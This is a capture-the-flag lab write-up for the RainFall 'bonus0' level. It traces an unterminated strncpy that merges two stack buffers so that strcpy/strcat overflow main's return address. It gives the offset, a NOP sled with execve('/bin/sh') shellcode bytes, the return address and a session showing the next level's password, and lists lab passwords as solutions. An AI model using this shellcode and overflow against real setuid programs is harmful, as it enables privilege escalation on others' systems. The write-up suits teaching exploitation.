# bonus0

| | |
| --- | --- |
| login | `bonus0` / `f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728` (level9's flag) |
| next pass (bonus1) | `cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9` |

First bonus, setuid bonus1. It asks for two things, one at a time:

```bash
bonus0@RainFall:~$ ./bonus0
 - HELLO
 - WORLD
HELLO WORLD
```

Two ` - ` prompts, two lines in, echoes them back joined by a space. So it reads two strings,
stitches them, prints the result. The whole bug is in how it reads and stitches.

One thing to notice right away: it only works like that if the two lines arrive separately. Pipe
them in one write and the first `read` swallows both, the second gets nothing, output is empty:

```bash
bonus0@RainFall:~$ printf 'HELLO\nWORLD\n' | ./bonus0     # one write -> broken
bonus0@RainFall:~$
```

So any exploit has to feed the two reads as separate chunks (a `sleep` between them does it). The
first time, I was certain the binary was broken. The binary was fine. I was the broken part.

Three functions (see `source`). `p(dst, prompt)` is the reader:

```
80484c3:  call puts            ; the " - " prompt
80484e1:  call read            ; read(0, buffer, 0x1000) = 4096 bytes
80484f7:  call strchr          ; strchr(buffer, '\n')
80484fc:  mov BYTE PTR [eax],0  ; ...turn that '\n' into a NUL
8048517:  call strncpy         ; strncpy(dst, buffer, 0x14) = 20 bytes
```

That `strncpy(dst, ., 20)` is the crack. `strncpy` copies at most 20 bytes and only
NUL-terminates if the source is shorter than 20. Feed it 20+ characters and `dst` comes back with
no terminator.

`pp(dst)` calls `p` twice into two stack buffers sitting right next to each other:

```
8048534:  call p               ; p(a, " - ")   a at ebp-0x30
8048547:  call p               ; p(b, " - ")   b at ebp-0x1c
8048559:  call strcpy          ; strcpy(dst, a)
8048588:  mov WORD PTR [eax],dx ; append " "   (the 2-byte separator at 0x80486a4)
8048598:  call strcat          ; strcat(dst, b)
```

`a` is at `ebp-0x30`, `b` at `ebp-0x1c`: exactly `0x14` = 20 bytes apart. So if the first input
fills `a` with 20 un-terminated bytes, `a` and `b` become one contiguous string, and
`strcpy(dst, a)` keeps copying straight through `a` into `b`. `dst` is `main`'s `char dst[42]` (at
`esp+0x16`), so that copy plus the `strcat` overruns it and walks over `main`'s saved return
address.

## finding the offset

`main`'s `dst` is what overflows, and the bytes that land on the saved EIP come from the second
input (the one `strcat` appends). Fill the first input with 20 bytes to trigger the merge, feed a
cyclic pattern as the second, read back EIP:

```
eip  0x41336141
```

`0x41336141` is `"Aa3A"`, which the wiremask generator puts at offset 9. So `input2[9:13]` is the
saved return address, everything else is filler.

## the shell

No `system` in the imports and no handy one-gadget, so I jump to my own shellcode. The stack is
executable (`readelf -l` shows `GNU_STACK ... RWE`) and ASLR is off (`randomize_va_space` is `0`),
so the classic move works: stash shellcode in an env var and return into it.

```bash
bonus0@RainFall:~$ export EGG=$(python -c 'print "\x90"*512 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"')
```

That tail is a no-null 21-byte `execve("/bin/sh")` (the same one level9 uses); the setuid euid
rides straight through `execve`, so nothing fancier is needed.

A 512-byte NOP sled up front means I only have to land somewhere in `EGG`, not on an exact byte.
Find roughly where it sits (ASLR off, so it's stable) with a tiny `getenv` helper
(`Ressources/getenv.c`, compiled on the VM):

```bash
bonus0@RainFall:~$ gcc -o /tmp/getenv /tmp/b0_getenv.c
bonus0@RainFall:~$ /tmp/getenv EGG
0xbffffcd7
```

bonus0's own copy sits a touch higher (its `argv[0]` is shorter than the helper's), so aim into
the middle of the sled at `0xbffffdd7`. Payload:

- `input1` = `"A"*20`: fills `a`, no terminator, merges it into `b`.
- `input2` = `"B"*9` + `\xd7\xfd\xff\xbf` + `"C"*7`: the return address at offset 9.

Feed the two as separate reads (the `sleep` matters), keep stdin open for the shell:

```bash
bonus0@RainFall:~$ sh /tmp/b0_exploit.sh
id
uid=2010(bonus0) gid=2010(bonus0) euid=2011(bonus1) egid=100(users) groups=2011(bonus1),...
cat /home/user/bonus1/.pass
cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9
```

EIP lands in the sled, slides into the shellcode, euid is bonus1, so bonus1's pass reads straight
out. `Ressources/exploit.sh` has the whole thing.
